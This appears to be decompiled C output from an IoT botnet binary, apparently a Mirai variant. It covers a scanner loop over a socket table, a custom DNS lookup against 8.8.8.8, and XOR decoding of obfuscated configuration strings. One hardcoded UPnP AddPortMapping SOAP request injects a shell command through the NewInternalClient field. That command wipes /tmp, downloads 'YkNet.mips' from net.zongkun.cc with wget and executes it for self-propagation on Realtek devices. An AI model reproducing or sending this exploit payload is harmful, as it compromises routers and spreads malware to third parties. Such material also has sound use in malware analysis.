                  ((((local_608 != *unaff_r8 || (local_60f != '\x06')) || (local_604 != -0x7a32)) ||
                   ((local_602 != local_758 || ((local_5f7 & 0x12) != 0x12)))))) ||
                 ((local_5f7 & 5) != 0)) ||
                (uVar4 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                          (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                local_60c !=
                (uVar4 * 0x1000000 | (uVar4 >> 8 & 0xff) << 0x10 | (uVar4 >> 0x10 & 0xff) << 8 |
                uVar4 >> 0x18)));
        if (0xff < iVar9) break;
        iVar5 = iVar9 * 0x2b68 + DAT_0009a6e0;
        while (*(int *)(iVar5 + 8) != 0) {
          iVar9 = iVar9 + 1;
          iVar5 = iVar5 + 0x2b68;
          if (iVar9 == 0x100) goto LAB_0001cb34;
        }
        *(uint *)(iVar5 + 0xc) = local_60c;
        *(undefined2 *)(iVar5 + 0x10) = 0x85ce;
        FUN_0001c68c();
      }
LAB_0001cb34:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar15 = 0;
      uVar4 = 0;
      local_734 = 0;
      do {
        puVar18 = (uint *)(iVar3 + local_734 * 0x2b68);
        uVar19 = puVar18[2];
        if (uVar19 != 0) {
          if (DAT_000976f4 - puVar18[1] < 6) {
            uVar10 = uVar19;
            if (uVar19 != 1) {
              uVar10 = uVar19 - 3;
            }
            if (uVar10 == 0 || (uVar19 == 1 || uVar19 - 3 == 1)) {
              iVar9 = FUN_000387b0();
              uVar19 = *puVar18;
              if ((int)uVar15 < (int)uVar19) {
                uVar15 = uVar19;
              }
              (&local_698)[iVar9] = (&local_698)[iVar9] | 1 << (uVar19 & 0x1f);
            }
            else {
              iVar9 = FUN_000387b0();
              uVar19 = *puVar18;
              if ((int)uVar4 < (int)uVar19) {
                uVar4 = uVar19;
              }
              auStack_718[iVar9] = auStack_718[iVar9] | 1 << (uVar19 & 0x1f);
            }
          }
          else {
            FUN_00035324(*(undefined4 *)(iVar3 + local_734 * 0x2b68));
            *puVar18 = 0xffffffff;
            puVar18[2] = 0;
            FUN_0002f648(puVar18[0x114]);
            puVar18[0xad9] = 0;
            FUN_0001fcb0(puVar18 + 6,0x438);
          }
        }
        local_734 = local_734 + 1;
        iVar3 = DAT_0009a6e0;
      } while (local_734 < 0x100);
      if ((int)uVar4 < (int)uVar15) {
        uVar4 = uVar15;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 3;
      uStack_724 = 0;
      FUN_00037220(uVar4 + 1,auStack_718,&local_698,0,&local_728);
      DAT_000976f4 = FUN_000330ec(0);
      local_734 = 0;
      do {
        iVar9 = DAT_0009a6e0;
        iVar3 = local_734 * 0x2b68;
        puVar18 = (uint *)(DAT_0009a6e0 + iVar3);
        if (*(int *)(DAT_0009a6e0 + iVar3) != -1) {
          iVar5 = FUN_000387b0();
          uVar4 = *(uint *)(iVar9 + iVar3);
          if (((&local_698)[iVar5] & 1 << (uVar4 & 0x1f)) == 0) {
LAB_0001ccec:
            iVar5 = FUN_000387b0(uVar4);
            uVar4 = *(uint *)(iVar9 + iVar3);
            if (((auStack_718[iVar5] & 1 << (uVar4 & 0x1f)) != 0) && (puVar18[2] != 0)) {
              puVar11 = puVar18 + 6;
              do {
                FUN_00035324(uVar4);
                if (puVar18[5] == 0x438) {
                  FUN_000317c0(puVar11,puVar18 + 0x16,0x3f8);
                  puVar18[5] = 0x3f8;
                }
                *piVar14 = 0;
                iVar5 = FUN_0001c794(*puVar18,(int)puVar11 + puVar18[5],0x438 - puVar18[5],0x4000);
                if (iVar5 == 0) {
                  *piVar14 = 0x68;
LAB_0001d074:
                  if (puVar18[2] != 3) {
                    FUN_00035324(*puVar18);
                    uVar4 = puVar18[0x114];
                    *(undefined4 *)(iVar9 + iVar3) = 0xffffffff;
                    puVar18[2] = 0;
                    FUN_0002f648(uVar4);
                    puVar18[0xad9] = 0;
                    FUN_0001fcb0(puVar11,0x438);
                    break;
                  }
                  FUN_00035324(*puVar18);
                  FUN_0001c68c(puVar18);
                }
                else {
                  if (iVar5 == -1) {
                    if (*piVar14 != 0xb) goto LAB_0001d074;
                    break;
                  }
                  puVar18[5] = puVar18[5] + iVar5;
                  puVar18[1] = DAT_000976f4;
                  iVar5 = FUN_0001fbbc(puVar11);
                  *(undefined1 *)((int)puVar18 + iVar5 + 0x18) = 0;
                  if (puVar18[2] == 2) {
                    pbVar6 = (byte *)FUN_000329a8(puVar11,&DAT_00078ac8);
                    while (pbVar6 != (byte *)0x0) {
                      uVar7 = FUN_00031e30(pbVar6);
                      FUN_000317c0(pbVar6,pbVar6 + 0xb,uVar7);
                      uVar4 = FUN_00031e30(pbVar6);
                      pbVar13 = pbVar6;
                      if (uVar4 != 0) {
                        do {
                          pbVar12 = pbVar13 + 1;
                          uVar15 = *pbVar13 - 0x20 & 0xff;
                          if ((uVar15 < 0x1c) && ((0x8000005U >> uVar15 & 1) != 0)) {
                            *pbVar13 = 0;
                            uVar4 = FUN_00031e30(pbVar6);
                          }
                          pbVar13 = pbVar12;
                        } while ((uint)((int)pbVar12 - (int)pbVar6) < uVar4);
                      }
                      uVar4 = puVar18[0xad9];
                      uVar15 = puVar18[0x114];
                      uVar7 = FUN_00031e00(pbVar6);
                      *(undefined4 *)(uVar15 + uVar4 * 4) = uVar7;
                      puVar18[0xad9] = puVar18[0xad9] + 1;
                      pbVar6 = (byte *)FUN_000329a8(0,&DAT_00078ac8);
                    }
                  }
                  if ((*(int *)puVar18[0x114] == 0) && (((int *)puVar18[0x114])[1] == 0)) {
                    FUN_00035324(*puVar18);
                    puVar18[2] = 0;
                    *puVar18 = 0xffffffff;
                    FUN_0002f648(puVar18[0x114]);
                    puVar18[0xad9] = 0;
                    FUN_0001fcb0(puVar11,0x438);
                  }
                  else {
                    FUN_00035324(*puVar18);
                    *puVar18 = 0xffffffff;
                    puVar18[2] = 3;
                    puVar18[0xad9] = 0;
                    FUN_0001fcb0(puVar11,0x438);
                  }
                }
                if (puVar18[2] == 0) break;
                uVar4 = *puVar18;
              } while( true );
            }
          }
          else {
            puVar21 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar5 = FUN_00038090();
            if (iVar5 == 0 && local_730 == 0) {
              if (puVar18[2] == 3) {
                puVar11 = puVar18 + 0x115;
                FUN_0001fc40(puVar11,
                             "POST /picsdesc.xml HTTP/1.1\r\nContent-Length: 771\r\nAccept-Encoding: gzip, deflate\r\nSOAPAction: urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping\r\nAccept: */*\r\nUser-Agent: Hello-World\r\nConnection: keep-alive\r\n\r\n<?xml version=\"1.0\" ?><s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"><s:Body><u:AddPortMapping xmlns:u=\"urn:schemas-upnp-org:service:WANIPConnection:1\"><NewRemoteHost></NewRemoteHost><NewExternalPort>47451</NewExternalPort><NewProtocol>TCP</NewProtocol><NewInternalPort>44382</NewInternalPort><NewInternalClient>`cd /tmp/; rm -rf *; cd /tmp/; wget http://net.zongkun.cc/HtgywqfUW1oeznWgpKPksPQTK69WyT6AqtmipfUMo9mJageutPOG1AelELkh698s -O YkNet.mips; chmod 777 YkNet.mips; ./YkNet.mips realtek.selfrep`</NewInternalClient><NewEnabled>1</NewEnabled><NewPortMappingDescription>syncthing</NewPortMappingDescription><NewLeaseDuration>0</NewLeaseDuration></u:AddPortMapping></s:Body></s:Envelope>\r\n\r\n"
                            );
                uVar16 = *(undefined4 *)(iVar9 + iVar3);
                uVar7 = FUN_0001fbbc(puVar11);
                FUN_00038424(uVar16,puVar11,uVar7,0x4000,puVar21);
                FUN_0001fcb0(puVar11,5000);
                FUN_0001fcb0(puVar18 + 6,0x438);
                puVar18[2] = 0;
                FUN_00035324(*(undefined4 *)(iVar9 + iVar3));
                *(undefined4 *)(iVar9 + iVar3) = 0xffffffff;
              }
              else {
                if (puVar18[2] != 4) {
                  uVar4 = FUN_0002ee64(0x100);
                  puVar18[2] = 3;
                  puVar18[0x114] = uVar4;
                  uVar4 = *(uint *)(iVar9 + iVar3);
                  goto LAB_0001ccec;
                }
                puVar18[2] = 0;
              }
            }
            else {
              FUN_00035324(*(undefined4 *)(iVar9 + iVar3));
              *(undefined4 *)(iVar9 + iVar3) = 0xffffffff;
              puVar18[2] = 0;
            }
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x100);
LAB_0001ca00:
      piVar14 = piVar17;
      unaff_r7 = DAT_000976f4;
    } while (DAT_000976f4 == local_754);
  } while( true );
}

// ---- FUN_0001d35c @ 0001d35c ----

void FUN_0001d35c(byte *param_1,int param_2,int *param_3)

{
  bool bVar1;
  uint uVar2;
  
  *param_3 = 1;
  uVar2 = (uint)*param_1;
  if (uVar2 == 0) {
    return;
  }
  bVar1 = false;
  do {
    while (0xbf < uVar2) {
      bVar1 = true;
      param_1 = (byte *)(param_2 + (uint)param_1[1] + uVar2 * 0x100 + -0xc000);
      uVar2 = (uint)*param_1;
      if (uVar2 == 0) goto LAB_0001d3c0;
    }
    param_1 = param_1 + 1;
    if (!bVar1) {
      *param_3 = *param_3 + 1;
    }
    uVar2 = (uint)*param_1;
  } while (uVar2 != 0);
LAB_0001d3c0:
  if (bVar1) {
    *param_3 = *param_3 + 1;
  }
  return;
}

// ---- FUN_0001d3d4 @ 0001d3d4 ----

void FUN_0001d3d4(char *param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  char cVar3;
  char *pcVar4;
  char *pcVar5;
  char *pcVar7;
  char *pcVar6;
  
  pcVar7 = param_1 + 1;
  iVar2 = FUN_0001fbbc(param_2);
  if (-1 < iVar2) {
    cVar3 = '\0';
    pcVar4 = pcVar7;
    pcVar6 = param_2;
    do {
      pcVar5 = pcVar6 + 1;
      cVar1 = *pcVar6;
      if (cVar1 == '\0' || cVar1 == '.') {
        *param_1 = cVar3;
        param_1 = pcVar4;
        cVar3 = '\0';
      }
      else {
        *pcVar4 = cVar1;
        cVar3 = cVar3 + '\x01';
      }
      pcVar4 = pcVar4 + 1;
      pcVar6 = pcVar5;
    } while (param_2 + iVar2 + 1 != pcVar5);
    pcVar7 = pcVar7 + iVar2 + 1;
  }
  *pcVar7 = '\0';
  return;
}

// ---- FUN_0001d448 @ 0001d448 ----

byte * FUN_0001d448(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  byte bVar1;
  ushort uVar2;
  byte *pbVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  ushort uVar9;
  undefined1 *puVar10;
  uint uVar11;
  undefined4 uVar12;
  byte *pbVar13;
  uint local_10d4;
  undefined4 local_10d0;
  undefined4 uStack_10cc;
  undefined4 local_10c8;
  undefined4 uStack_10c4;
  undefined4 local_10bc;
  undefined4 local_10b8;
  undefined4 local_10b4;
  undefined4 local_10b0;
  uint auStack_10ac [32];
  undefined2 local_102c;
  undefined2 local_102a;
  undefined2 local_1028;
  undefined1 uStack_1020;
  undefined4 auStack_101f [508];
  ushort local_82c [3];
  ushort local_826;
  undefined1 auStack_820 [5];
  undefined1 auStack_81b [2031];
  int local_2c;
  
  local_2c = *DAT_0001d824;
  pbVar3 = (byte *)FUN_000300c0(1,8,param_3,0);
  FUN_00031a70(&local_102c,0,0x800);
  FUN_00031a70(local_82c,0,0x800);
  puVar10 = &uStack_1020;
  FUN_0001d3d4(puVar10,param_1);
  iVar4 = FUN_0001fbbc(puVar10);
  local_10bc = 0;
  local_10b8 = 0;
  local_10b4 = 0;
  local_10b0 = 0;
  iVar5 = FUN_0001fbbc(puVar10);
  uVar6 = FUN_0001c3dc();
  uVar11 = (uint)((ulonglong)uVar6 * 0x800080008001 >> 0x2f);
  FUN_0001fcb0(&local_10bc,0x10,(int)((ulonglong)uVar6 * 0x80008001));
  local_102c = (undefined2)uVar11;
  local_10b8 = 0x8080808;
  local_10bc = 0x35000002;
  local_102a = 1;
  local_1028 = 0x100;
  *(undefined4 *)((int)auStack_101f + iVar4) = 0x1000100;
  iVar4 = 5;
LAB_0001d554:
  do {
    uVar6 = FUN_00038790(2,2,0);
    if (uVar6 != 0xffffffff) {
      iVar7 = FUN_00037fa0(uVar6,&local_10bc,0x10);
      if ((iVar7 == -1) ||
         (iVar7 = FUN_00038424(uVar6,&local_102c,iVar5 + 0x11,0x4000), iVar7 == -1)) {
        FUN_0003482c(1);
      }
      else {
        uVar8 = FUN_000353dc(uVar6,3,0);
        FUN_000353dc(uVar6,4,uVar8 | 0x800);
        FUN_00031a70(auStack_10ac,0,0x80);
        iVar7 = FUN_000387b0(uVar6);
        local_10c8 = 0;
        uStack_10c4 = 0;
        local_10d0 = 5;
        uStack_10cc = 0;
        uVar8 = 1 << (uVar6 & 0x1f);
        auStack_10ac[iVar7] = auStack_10ac[iVar7] | uVar8;
        iVar7 = FUN_00037220(uVar6 + 1,auStack_10ac,0,0,&local_10d0);
        if (iVar7 == -1) goto LAB_0001d6b0;
        if (iVar7 != 0) {
          iVar7 = FUN_000387b0(uVar6);
          if ((uVar8 & auStack_10ac[iVar7]) == 0) goto LAB_0001d6b0;
          uVar8 = FUN_00038344(uVar6,local_82c,0x800,0x4000,0,0);
          iVar7 = FUN_0001fbbc(puVar10);
          if (iVar7 + 0x11U <= uVar8) {
            puVar10 = auStack_820;
            iVar7 = FUN_0001fbbc(puVar10);
            if (((uint)local_82c[0] == (uVar11 & 0xffff)) && (local_826 != 0)) {
              uVar9 = local_826 << 8 | local_826 >> 8;
              puVar10 = puVar10 + iVar7 + 5;
              do {
                FUN_0001d35c(puVar10,local_82c,&local_10d4);
                iVar4 = local_10d4 + 10;
                if ((*(short *)(puVar10 + local_10d4) == 0x100) &&
                   (*(short *)(puVar10 + local_10d4 + 2) == 0x100)) {
                  uVar2 = *(ushort *)(puVar10 + local_10d4 + 8);
                  if (uVar2 == 0x400) {
                    bVar1 = *pbVar3;
                    uVar12 = *(undefined4 *)(puVar10 + local_10d4 + 10);
                    iVar7 = bVar1 + 1;
                    iVar5 = FUN_0002f918(*(undefined4 *)(pbVar3 + 4),iVar7 * 4);
                    *pbVar3 = (byte)iVar7;
                    *(undefined4 *)(iVar5 + (uint)bVar1 * 4) = uVar12;
                    *(int *)(pbVar3 + 4) = iVar5;
                  }
                  uVar11 = (uVar2 & 0xff) << 8 | (uint)(uVar2 >> 8);
                }
                else {
                  FUN_0001d35c(puVar10 + iVar4,local_82c,&local_10d4);
                  uVar11 = local_10d4;
                }
                puVar10 = puVar10 + iVar4 + uVar11;
                uVar9 = uVar9 - 1;
              } while (uVar9 != 0);
LAB_0001d6b0:
              FUN_00035324(uVar6);
              pbVar13 = pbVar3;
              if (*pbVar3 == 0) {
                if (*(int *)(pbVar3 + 4) != 0) {
                  FUN_0002f648();
                }
                pbVar13 = (byte *)0x0;
                FUN_0002f648(pbVar3);
              }
              if (local_2c == *DAT_0001d824) {
                return pbVar13;
              }
              FUN_00038940();
            }
          }
        }
      }
      if (iVar4 == 1) goto LAB_0001d6b0;
      iVar4 = iVar4 + -1;
      FUN_00035324(uVar6);
      goto LAB_0001d554;
    }
    FUN_0003482c(1);
    iVar4 = iVar4 + -1;
    if (iVar4 == 0) goto LAB_0001d6b0;
  } while( true );
}

// ---- FUN_0001d828 @ 0001d828 ----

void FUN_0001d828(int param_1)

{
  if (param_1 == 0) {
    return;
  }
  if (*(int *)(param_1 + 4) != 0) {
    FUN_0002f648();
  }
  FUN_0002f648(param_1);
  return;
}

// ---- FUN_0001d850 @ 0001d850 ----

void FUN_0001d850(int param_1)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = DAT_00096688;
  if (*(short *)(&DAT_0009a770 + param_1 * 8) == 0) {
    return;
  }
  bVar1 = (byte)DAT_00096688;
  iVar3 = 0;
  do {
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ bVar1;
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 8);
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x10);
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x18);
    iVar3 = iVar3 + 1;
  } while (iVar3 < (int)(uint)*(ushort *)(&DAT_0009a770 + param_1 * 8));
  return;
}

// ---- FUN_0001d8e0 @ 0001d8e0 ----

void FUN_0001d8e0(void)

{
  undefined4 uVar1;
  
  uVar1 = FUN_0002ee64(0x25);
  FUN_0001fc8c(uVar1,&DAT_0007a910,0x25);
  DAT_0009a778 = 0x25;
  DAT_0009a774 = uVar1;
  uVar1 = FUN_0002ee64(0x1b);
  FUN_0001fc8c(uVar1,&DAT_0007a938,0x1b);
  DAT_0009a780 = 0x1b;
  DAT_0009a77c = uVar1;
  uVar1 = FUN_0002ee64(0xf);
  FUN_0001fc8c(uVar1,"JAP\n^KJCOQJ\nGG$",0xf);
  DAT_0009a8b8 = 0xf;
  DAT_0009a8b4 = uVar1;
  uVar1 = FUN_0002ee64(0xf);
  FUN_0001fc8c(uVar1,"JAP\n^KJCOQJ\nGG$",0xf);
  DAT_0009a8c0 = 0xf;
  DAT_0009a8bc = uVar1;
  uVar1 = FUN_0002ee64(7);
  FUN_0001fc8c(uVar1,&DAT_0007a964,7);
  DAT_0009a788 = 7;
  DAT_0009a784 = uVar1;
  uVar1 = FUN_0002ee64(5);
  FUN_0001fc8c(uVar1,&DAT_0007a96c,5);
  DAT_0009a790 = 5;
  DAT_0009a78c = uVar1;
  uVar1 = FUN_0002ee64(4);
  FUN_0001fc8c(uVar1,&DAT_0007a974,4);
  DAT_0009a798 = 4;
  DAT_0009a794 = uVar1;
  uVar1 = FUN_0002ee64(5);
  FUN_0001fc8c(uVar1,&DAT_0007a97c,5);
  DAT_0009a8c8 = 5;
  DAT_0009a8c4 = uVar1;
  uVar1 = FUN_0002ee64(8);
  FUN_0001fc8c(uVar1,&DAT_0007a984,8);
  DAT_0009a7a8 = 8;
  DAT_0009a7a4 = uVar1;
  uVar1 = FUN_0002ee64(0xe);
  FUN_0001fc8c(uVar1,&DAT_0007a990,0xe);
  DAT_0009a7a0 = 0xe;
  DAT_0009a79c = uVar1;
  uVar1 = FUN_0002ee64(9);
  FUN_0001fc8c(uVar1,&DAT_0007a9a0,9);
  DAT_0009a7b0 = 9;
  DAT_0009a7ac = uVar1;
  uVar1 = FUN_0002ee64(6);
  FUN_0001fc8c(uVar1,&DAT_0007a9ac,6);
  DAT_0009a7b8 = 6;
  DAT_0009a7b4 = uVar1;
  uVar1 = FUN_0002ee64(0x10);
  FUN_0001fc8c(uVar1,&DAT_0007a9b4,0x10);
  DAT_0009a7c0 = 0x10;
  DAT_0009a7bc = uVar1;
  uVar1 = FUN_0002ee64(7);
  FUN_0001fc8c(uVar1,"UP\\FKP$",7);
  DAT_0009a7c8 = 7;
  DAT_0009a7c4 = uVar1;
  uVar1 = FUN_0002ee64(2);
  FUN_0001fc8c(uVar1,&DAT_0007a9d0,2);
  DAT_0009a7d0 = 2;
  DAT_0009a7cc = uVar1;
  uVar1 = FUN_0002ee64(4);
  FUN_0001fc8c(uVar1,&DAT_0007a9d4,4);
  DAT_0009a7d8 = 4;
  DAT_0009a7d4 = uVar1;
  uVar1 = FUN_0002ee64(4);
  FUN_0001fc8c(uVar1,&DAT_0007a9dc,4);
  DAT_0009a7e0 = 4;
  DAT_0009a7dc = uVar1;
  uVar1 = FUN_0002ee64(4);
  FUN_0001fc8c(uVar1,&DAT_0007a9e4,4);
  DAT_0009a7e8 = 4;
  DAT_0009a7e4 = uVar1;
  uVar1 = FUN_0002ee64(5);
  FUN_0001fc8c(uVar1,"IMTW$",5);
  DAT_0009a7f0 = 5;
  DAT_0009a7ec = uVar1;
  uVar1 = FUN_0002ee64(5);
  FUN_0001fc8c(uVar1,"ITWH$",5);
  DAT_0009a7f8 = 5;
  DAT_0009a7f4 = uVar1;
  uVar1 = FUN_0002ee64(4);
  FUN_0001fc8c(uVar1,&DAT_0007a9fc,4);
  DAT_0009a800 = 4;
  DAT_0009a7fc = uVar1;
  uVar1 = FUN_0002ee64(4);
  FUN_0001fc8c(uVar1,&DAT_0007aa04,4);
  DAT_0009a808 = 4;
  DAT_0009a804 = uVar1;
  uVar1 = FUN_0002ee64(6);
  FUN_0001fc8c(uVar1,&DAT_0007aa0c,6);
  DAT_0009a8d0 = 6;
  DAT_0009a8cc = uVar1;
  uVar1 = FUN_0002ee64(6);
  FUN_0001fc8c(uVar1,"LEOEM$",6);
  DAT_0009a8d8 = 6;
  DAT_0009a8d4 = uVar1;
  uVar1 = FUN_0002ee64(6);
  FUN_0001fc8c(uVar1,"WLAHH$",6);
  DAT_0009a860 = 6;
  DAT_0009a85c = uVar1;
  uVar1 = FUN_0002ee64(7);
  FUN_0001fc8c(uVar1,"AJEFHA$",7);
  DAT_0009a868 = 7;
  DAT_0009a864 = uVar1;
  uVar1 = FUN_0002ee64(7);
  FUN_0001fc8c(uVar1,"W]WPAI$",7);
  DAT_0009a870 = 7;
  DAT_0009a86c = uVar1;
  uVar1 = FUN_0002ee64(3);
  FUN_0001fc8c(uVar1,&DAT_0007aa34,3);
  DAT_0009a878 = 3;
  DAT_0009a874 = uVar1;
  uVar1 = FUN_0002ee64(0xb);
  FUN_0001fc8c(uVar1,"HMJQ\\WLAHH$",0xb);
  DAT_0009a880 = 0xb;
  DAT_0009a87c = uVar1;
  uVar1 = FUN_0002ee64(0x13);
  FUN_0001fc8c(uVar1,&DAT_0007aa44,0x13);
  DAT_0009a888 = 0x13;
  DAT_0009a884 = uVar1;
  uVar1 = FUN_0002ee64(0x18);
  FUN_0001fc8c(uVar1,&DAT_0007aa58,0x18);
  DAT_0009a890 = 0x18;
  DAT_0009a88c = uVar1;
  uVar1 = FUN_0002ee64(9);
  FUN_0001fc8c(uVar1,"JGKVVAGP$",9);
  DAT_0009a898 = 9;
  DAT_0009a894 = uVar1;
  uVar1 = FUN_0002ee64(5);
  FUN_0001fc8c(uVar1,"KCMJ$",5);
  DAT_0009a8a8 = 5;
  DAT_0009a8a4 = uVar1;
  uVar1 = FUN_0002ee64(8);
  FUN_0001fc8c(uVar1,"EWWSKV@$",8);
  DAT_0009a8a0 = 8;
  DAT_0009a89c = uVar1;
  uVar1 = FUN_0002ee64(6);
  FUN_0001fc8c(uVar1,"AJPAV$",6);
  DAT_0009a8b0 = 6;
  DAT_0009a8ac = uVar1;
  uVar1 = FUN_0002ee64(0xe);
  FUN_0001fc8c(uVar1,&DAT_0007aa9c,0xe);
  DAT_0009a810 = 0xe;
  DAT_0009a80c = uVar1;
  uVar1 = FUN_0002ee64(0x13);
  FUN_0001fc8c(uVar1,&DAT_0007aaac,0x13);
  DAT_0009a818 = 0x13;
  DAT_0009a814 = uVar1;
  uVar1 = FUN_0002ee64(0xf);
  FUN_0001fc8c(uVar1,&DAT_0007aac0,0xf);
  DAT_0009a820 = 0xf;
  DAT_0009a81c = uVar1;
  uVar1 = FUN_0002ee64(0xe);
  FUN_0001fc8c(uVar1,&DAT_0007aad0,0xe);
  DAT_0009a828 = 0xe;
  DAT_0009a824 = uVar1;
  uVar1 = FUN_0002ee64(0x17);
  FUN_0001fc8c(uVar1,&DAT_0007aae0,0x17);
  DAT_0009a830 = 0x17;
  DAT_0009a82c = uVar1;
  uVar1 = FUN_0002ee64(0x17);
  FUN_0001fc8c(uVar1,&DAT_0007aaf8,0x17);
  DAT_0009a838 = 0x17;
  DAT_0009a834 = uVar1;
  uVar1 = FUN_0002ee64(0xf);
  FUN_0001fc8c(uVar1,&DAT_0007ab10,0xf);
  DAT_0009a840 = 0xf;
  DAT_0009a83c = uVar1;
  uVar1 = FUN_0002ee64(0x16);
  FUN_0001fc8c(uVar1,&DAT_0007ab20,0x16);
  DAT_0009a848 = 0x16;
  DAT_0009a844 = uVar1;
  uVar1 = FUN_0002ee64(0xe);
  FUN_0001fc8c(uVar1,&DAT_0007ab38,0xe);
  DAT_0009a850 = 0xe;
  DAT_0009a84c = uVar1;
  uVar1 = FUN_0002ee64(0xf);
  FUN_0001fc8c(uVar1,&DAT_0007ab48,0xf);
  DAT_0009a858 = 0xf;
  DAT_0009a854 = uVar1;
  uVar1 = FUN_0002ee64(0x15);
  FUN_0001fc8c(uVar1,&DAT_0007ab58,0x15);
  DAT_0009a9d8 = 0x15;
  DAT_0009a9d4 = uVar1;
  uVar1 = FUN_0002ee64(0x11);
  FUN_0001fc8c(uVar1,&DAT_0007ab70,0x11);
  DAT_0009a9e0 = 0x11;
  DAT_0009a9dc = uVar1;
  uVar1 = FUN_0002ee64(0xc);
  FUN_0001fc8c(uVar1,&DAT_0007ab84,0xc);
  DAT_0009a9e8 = 0xc;
  DAT_0009a9e4 = uVar1;
  uVar1 = FUN_0002ee64(0x17);
  FUN_0001fc8c(uVar1,&DAT_0007ab94,0x17);
  DAT_0009a8e0 = 0x17;
  DAT_0009a8dc = uVar1;
  uVar1 = FUN_0002ee64(0x53);
  FUN_0001fc8c(uVar1,&DAT_0007abac,0x53);
  DAT_0009a8e8 = 0x53;
  DAT_0009a8e4 = uVar1;
  uVar1 = FUN_0002ee64(0x20);
  FUN_0001fc8c(uVar1,&DAT_0007ac00,0x20);
  DAT_0009a8f0 = 0x20;
  DAT_0009a8ec = uVar1;
  uVar1 = FUN_0002ee64(0x30);
  FUN_0001fc8c(uVar1,&DAT_0007ac24,0x30);
  DAT_0009a8f8 = 0x30;
  DAT_0009a8f4 = uVar1;
  uVar1 = FUN_0002ee64(0xc);
  FUN_0001fc8c(uVar1,&DAT_0007ac58,0xc);
  DAT_0009a900 = 0xc;
  DAT_0009a8fc = uVar1;
  uVar1 = FUN_0002ee64(9);
  FUN_0001fc8c(uVar1,&DAT_0007ac68,9);
  DAT_0009a908 = 9;
  DAT_0009a904 = uVar1;
  uVar1 = FUN_0002ee64(10);
  FUN_0001fc8c(uVar1,&DAT_0007ac74,10);
  DAT_0009a910 = 10;
  DAT_0009a90c = uVar1;
  uVar1 = FUN_0002ee64(0xc);
  FUN_0001fc8c(uVar1,&DAT_0007ac80,0xc);
  DAT_0009a918 = 0xc;
  DAT_0009a914 = uVar1;
  uVar1 = FUN_0002ee64(0x10);
  FUN_0001fc8c(uVar1,&DAT_0007ac90,0x10);
  DAT_0009a920 = 0x10;
  DAT_0009a91c = uVar1;
  uVar1 = FUN_0002ee64(0x13);
  FUN_0001fc8c(uVar1,&DAT_0007aca4,0x13);
  DAT_0009a928 = 0x13;
  DAT_0009a924 = uVar1;
  uVar1 = FUN_0002ee64(8);
  FUN_0001fc8c(uVar1,"GLQJOA@$",8);
  DAT_0009a930 = 8;
  DAT_0009a92c = uVar1;
  uVar1 = FUN_0002ee64(0xb);
  FUN_0001fc8c(uVar1,"OAAT\tEHMRA$",0xb);
  DAT_0009a938 = 0xb;
  DAT_0009a934 = uVar1;
  uVar1 = FUN_0002ee64(0xc);
  FUN_0001fc8c(uVar1,&DAT_0007acc4,0xc);
  DAT_0009a940 = 0xc;
  DAT_0009a93c = uVar1;
  uVar1 = FUN_0002ee64(0x12);
  FUN_0001fc8c(uVar1,&DAT_0007acd4,0x12);
  DAT_0009a948 = 0x12;
  DAT_0009a944 = uVar1;
  uVar1 = FUN_0002ee64(0x19);
  FUN_0001fc8c(uVar1,&DAT_0007ace8,0x19);
  DAT_0009a950 = 0x19;
  DAT_0009a94c = uVar1;
  uVar1 = FUN_0002ee64(0x6f);
  FUN_0001fc8c(uVar1,&DAT_0007ad04,0x6f);
  DAT_0009a958 = 0x6f;
  DAT_0009a954 = uVar1;
  uVar1 = FUN_0002ee64(0x6f);
  FUN_0001fc8c(uVar1,&DAT_0007ad74,0x6f);
  DAT_0009a960 = 0x6f;
  DAT_0009a95c = uVar1;
  uVar1 = FUN_0002ee64(0x6e);
  FUN_0001fc8c(uVar1,&DAT_0007ade4,0x6e);
  DAT_0009a968 = 0x6e;
  DAT_0009a964 = uVar1;
  uVar1 = FUN_0002ee64(0x6e);
  FUN_0001fc8c(uVar1,&DAT_0007ae54,0x6e);
  DAT_0009a970 = 0x6e;
  DAT_0009a96c = uVar1;
  uVar1 = FUN_0002ee64(0x75);
  FUN_0001fc8c(uVar1,&DAT_0007aec4,0x75);
  DAT_0009a978 = 0x75;
  DAT_0009a974 = uVar1;
  uVar1 = FUN_0002ee64(0x40);
  FUN_0001fc8c(uVar1,&DAT_0007af3c,0x40);
  DAT_0009a980 = 0x40;
  DAT_0009a97c = uVar1;
  uVar1 = FUN_0002ee64(0x7b);
  FUN_0001fc8c(uVar1,&DAT_0007af80,0x7b);
  DAT_0009a988 = 0x7b;
  DAT_0009a984 = uVar1;
  uVar1 = FUN_0002ee64(0x67);
  FUN_0001fc8c(uVar1,&DAT_0007affc,0x67);
  DAT_0009a990 = 0x67;
  DAT_0009a98c = uVar1;
  uVar1 = FUN_0002ee64(0x7b);
  FUN_0001fc8c(uVar1,&DAT_0007b064,0x7b);
  DAT_0009a998 = 0x7b;
  DAT_0009a994 = uVar1;
  uVar1 = FUN_0002ee64(0x50);
  FUN_0001fc8c(uVar1,&DAT_0007b0e0,0x50);
  DAT_0009a9a0 = 0x50;
  DAT_0009a99c = uVar1;
